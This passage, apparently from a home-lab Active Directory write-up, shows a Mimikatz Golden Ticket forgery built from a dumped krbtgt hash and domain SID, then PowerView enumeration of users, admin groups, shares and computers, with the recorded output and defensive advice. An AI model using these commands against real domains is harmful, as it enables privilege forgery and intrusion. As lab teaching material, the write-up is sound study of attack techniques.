    NTLM : 5508500012cc005cf7082a9a89ebdfdf
    LM   :
  Hash NTLM: 5508500012cc005cf7082a9a89ebdfdf
  ntlm-0  : 5508500012cc005cf7082a9a89ebdfdf
  lm  - 0 : 372f405db05d3cafd27f8e6a4a097b2c

...

* Kerberos
  Default Salt : CONTROLLER.LOCALkrbtgt

  Credentials
    des_cbc_md5 : 64ef5d43922fb35d

...
```

The key details from this output are:

``` text
Domain : CONTROLLER / S-1-5-21-849420856-2351964222-986696166

User : krbtgt

Primary
NTLM : 5508500012cc005cf7082a9a89ebdfdf
```

The domain SID is required to identify the domain in which the ticket is
being forged. The `krbtgt` key material is the critical secret used to
sign/encrypt the forged ticket material, depending on the Kerberos
encryption type.

![](AD/7/22.png)

### 2. Golden Ticket Demonstration

The recorded Mimikatz command was:

``` text
mimikatz # kerberos::golden /user:Administrator /domain:controller.local /sid:S-1-5-21-849420856-2351964222-986696166 /krbtgt:5508500012cc005cf7082a9a89ebdfdf /id:500
```

The command specifies:

-   `kerberos::golden`: Invokes Mimikatz's Golden Ticket functionality.
-   `/user:Administrator`: Sets the identity represented by the forged
    ticket.
-   `/domain:controller.local`: Specifies the target AD domain.
-   `/sid:...`: Supplies the domain SID.
-   `/krbtgt:...`: Supplies the `krbtgt` NTLM key material from the lab.
-   `/id:500`: Sets the user's RID to 500, the built-in Administrator
    RID.

The recorded output:

``` text
User       : Administrator
Domain     : controller.local (CONTROLLER)
SID        : S-1-5-21-849420856-2351964222-986696166
User Id    : 500
Groups Id  : *513 512 520 518 519
ServiceKey : 5508500012cc005cf7082a9a89ebdfdf - rc4_hmac_nt
Lifetime   : 11/30/2026 1:00:11 PM ; 11/27/2036 1:00:11 PM
  -> Ticket : ticket.kirbi

* PAC generated
* PAC signed
* EncTicketPart generated
* EncTicketPart encrypted
* KrbCred generated

Final Ticket Saved to file !
```

The output confirms that Mimikatz generated a Kerberos ticket and saved
it as:

``` text
ticket.kirbi
```

The displayed group RIDs include:

    RID Group
  ----- -----------------------------
    513 Domain Users
    512 Domain Admins
    520 Group Policy Creator Owners
    518 Schema Admins
    519 Enterprise Admins

The group memberships shown are claims embedded in the generated ticket.
They should not be confused with a verified change to the actual Active
Directory account's group memberships.

![](AD/7/23.png)

### 3. About the Final Command

The original session then ran:

``` text
mimikatz # misc::cmd
```

Recorded output:

``` text
Patch OK for 'cmd.exe' from 'DisableCMD' to 'KiwiAndCMD' @ 00007FF6185843B8
```

This output indicates that Mimikatz patched the `cmd.exe` restriction
associated with the `DisableCMD` setting. It is **not, by itself,
evidence that the Golden Ticket was injected or that the resulting
command prompt authenticated as Domain Administrator**.

The earlier `kerberos::golden` output explicitly states that the ticket
was saved to `ticket.kirbi`. Ticket generation and ticket use are
separate stages. A complete validation would need to establish that the
ticket was loaded into the intended logon session and that the resulting
Kerberos authentication was accepted by a domain resource.

Therefore, this PoC documents **Golden Ticket generation**. The supplied
output does not independently establish successful ticket injection or
access to every domain resource.

### Understanding the Impact

A Golden Ticket attack is especially serious because the `krbtgt`
account is central to the domain's Kerberos trust model.

If the `krbtgt` secret is compromised, an attacker may be able to forge
TGTs that represent privileged identities. This can enable unauthorized
access to domain resources and undermine confidence in Kerberos
authentication.

From a defensive perspective:

-   Protect Domain Controllers and restrict privileged access.
-   Monitor for unusual Kerberos ticket lifetimes, encryption types and
    authentication patterns.
-   Investigate unexpected privileged group claims and anomalous ticket
    activity.
-   If `krbtgt` compromise is confirmed, follow Microsoft's domain
    recovery guidance for resetting the `krbtgt` password twice,
    allowing for replication and operational requirements between
    resets.

---

## 🦅 PowerView

PowerView is a PowerShell-based Active Directory reconnaissance and
enumeration tool from the PowerSploit project. It provides functions for
querying domain users, groups, computers, domain controllers, trusts,
permissions and network shares.

Rather than manually querying individual directory attributes, PowerView
offers a collection of commands that make it easier to inspect an Active
Directory environment from PowerShell.

**Scope note:** The following demonstration was performed in a separate
external lab. It was not part of the AD Genesis lab environment
described earlier in this repository. The machine, domain and output
below belong to that external environment.

### 1. Load PowerView

On the Windows machine, open an elevated PowerShell session and launch
PowerShell with an execution-policy bypass for that process:

**Windows Machine: PowerShell (Administrator)**

``` powershell
powershell -ep bypass
```

Load the PowerView script:

``` powershell
.\Downloads\PowerView.ps1
```

The script loads PowerView's functions into the current PowerShell
session. The command itself does not need to produce output to indicate
that the functions have been loaded.

> **Note:** An execution-policy bypass does not make a script
> trustworthy. Only run scripts you have inspected and obtained from a
> source you trust. The bypass shown here is for the isolated lab
> demonstration.

### 2. Enumerate Domain Users

Let's start by listing domain user objects and displaying only their
common names:

``` powershell
Get-NetUser | select cn
```

The recorded output:

``` text
cn
--
Administrator
Guest
krbtgt
Machine-1
Admin2
Machine-2
SQL Service
POST{P0W3RV13W_FTW}
sshd
```

`Get-NetUser` queries user objects in Active Directory. Selecting the
`cn` property keeps the output concise by displaying the Common Name
attribute.

This is a useful first step when building an inventory of domain
accounts and identifying accounts that may deserve closer review.

### 3. Enumerate Groups with Administrative Names

Next, search for group names containing the word `admin`:

``` powershell
Get-NetGroup -GroupName *admin*
```

Recorded output:

``` text
Administrators
Hyper-V Administrators
Storage Replica Administrators
Schema Admins
Enterprise Admins
Domain Admins
Key Admins
Enterprise Key Admins
DnsAdmins
```

This query is a name-based search. It returns groups whose names match
the supplied wildcard; it does **not** establish that every returned
group has Domain Admin privileges.

For an assessment, group names are only the starting point. Membership,
nested groups and effective permissions must also be reviewed before
determining what access a group actually grants.

### 4. Find Network Shares

PowerView also includes functionality for discovering accessible network
shares.

Run:

``` powershell
Invoke-ShareFinder
```

Recorded output:

``` text
\\Domain-Controller.CONTROLLER.local\ADMIN$  - Remote Admin
\\Domain-Controller.CONTROLLER.local\C$      - Default share
\\Domain-Controller.CONTROLLER.local\IPC$    - Remote IPC
\\Domain-Controller.CONTROLLER.local\NETLOGON - Logon server share
\\Domain-Controller.CONTROLLER.local\Share   -
\\Domain-Controller.CONTROLLER.local\SYSVOL  - Logon server share
```

A quick explanation of the results:

-   `ADMIN$`: Administrative share associated with the Windows
    directory.
-   `C$`: Default administrative share for the system drive.
-   `IPC$`: Used for inter-process communication and certain network
    operations.
-   `NETLOGON`: Domain logon scripts and related domain logon resources.
-   `SYSVOL`: Domain-wide replication share containing Group Policy data
    and other domain files.
-   `Share`: A separately configured share discovered in this
    environment.

The presence of a share does not automatically mean that the current
account can read or write everything inside it. Access depends on share
permissions and the underlying NTFS permissions.

The custom `Share` entry is particularly worth reviewing during an
assessment because its purpose and access controls are not apparent from
the share name alone.

### 5. Enumerate Domain Computers

To retrieve detailed computer-object information, use:

``` powershell
Get-NetComputer -fulldata
```

The recorded output included the following information for the Domain
Controller:

``` text
pwdlastset          : 11/30/2026 11:56:02 AM
logoncount          : 82
msds-generationid   : {162, 67, 36, 236...}
serverreferencebl   : CN=DOMAIN-CONTROLLER,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=CONTROLLER,DC=local
badpasswordtime     : 12/31/1600 4:00:00 PM
distinguishedname   : CN=DOMAIN-CONTROLLER,OU=Domain Controllers,DC=CONTROLLER,DC=local
objectclass         : {top, person, organizationalPerson, user...}
lastlogontimestamp  : 11/30/2026 11:56:25 AM
name                : DOMAIN-CONTROLLER
primarygroupid      : 516
```

The command returns a larger set of attributes; the output above is only
an excerpt.

Some useful attributes:

-   `pwdlastset`: Password-last-set timestamp for the computer account.
-   `logoncount`: Recorded logon count.
-   `distinguishedname`: The object's full location in the directory.
-   `lastlogontimestamp`: Replicated last-logon timestamp; it is not
    necessarily an exact real-time logon record.
-   `primarygroupid`: RID of the object's primary group.
-   `objectclass`: Directory object classes associated with the object.

This information can help identify computer accounts, understand their
placement in the directory and gather context for further enumeration.

![](AD/7/18.png)

### PowerView Takeaways

PowerView is useful for quickly building an overview of an Active
Directory environment:

  Function               Purpose
  ---------------------- --------------------------------------
  `Get-NetUser`          Enumerates domain user objects.
  `Get-NetGroup`         Enumerates domain groups.
  `Invoke-ShareFinder`   Discovers accessible network shares.
  `Get-NetComputer`      Enumerates domain computer objects.

The commands demonstrated here cover only a small part of PowerView's
functionality. The important point is to correlate the results: users,
group memberships, computer objects and share permissions can reveal
useful context that is not obvious from any one query.

---

## 📚 References

### My Projects

- [Kerberos](https://github.com/AdityaBhatt3010/Kerberos)
- [AD Genesis](https://github.com/AdityaBhatt3010/AD-Genesis)
- [CrackMapExec – Active Directory Exploitation & Enumeration](https://github.com/AdityaBhatt3010/CrackMapExec-Active-Directory-Exploitation-and-Enumeration)
- [BloodHound – Active Directory Enumeration](https://github.com/AdityaBhatt3010/BloodHound-Active-Directory-Enumeration)

### Tools

- [CrackMapExec](https://github.com/byt3bl33d3r/CrackMapExec)
- [BloodHound](https://github.com/SpecterOps/BloodHound)
- [Impacket](https://github.com/fortra/impacket)
- [Mimikatz](https://github.com/gentilkiwi/mimikatz)
- [Hashcat](https://github.com/hashcat/hashcat)
- [PowerView / PowerSploit](https://github.com/PowerShellMafia/PowerSploit)
- [BloodHound.py](https://github.com/dirkjanm/BloodHound.py)
- [NetExec](https://github.com/Pennyw0rth/NetExec)
- [Neo4j](https://neo4j.com/)

---

## ☠️ The Hunt Continues

And that's a wrap!

We've covered quite a bit in this lab, from initial reconnaissance and SMB authentication testing to Active Directory enumeration, remote execution, BloodHound collection and Kerberoasting.

But Active Directory security is a much bigger playground.

There's still plenty to explore, including:

- BloodHound attack-path analysis and privilege escalation.
- ACL abuse and delegation attacks.
- AS-REP Roasting and other Kerberos-related attack techniques.
- Lateral movement and persistence.
- Detection opportunities and defensive countermeasures.

These are potential areas for further exploration as the project evolves.

This write-up brings together the core AD assessment workflow and additional techniques demonstrated in separate external labs.

Until the next hunt.

**Happy hunting.** 🐉

**Aditya Bhatt**

*Security Research | Active Directory | Red Teaming | Offensive Security*

---

**Disclaimer:** All demonstrations were conducted in my own isolated home lab for educational and research purposes. Do not attempt these techniques against systems without explicit authorization.

---
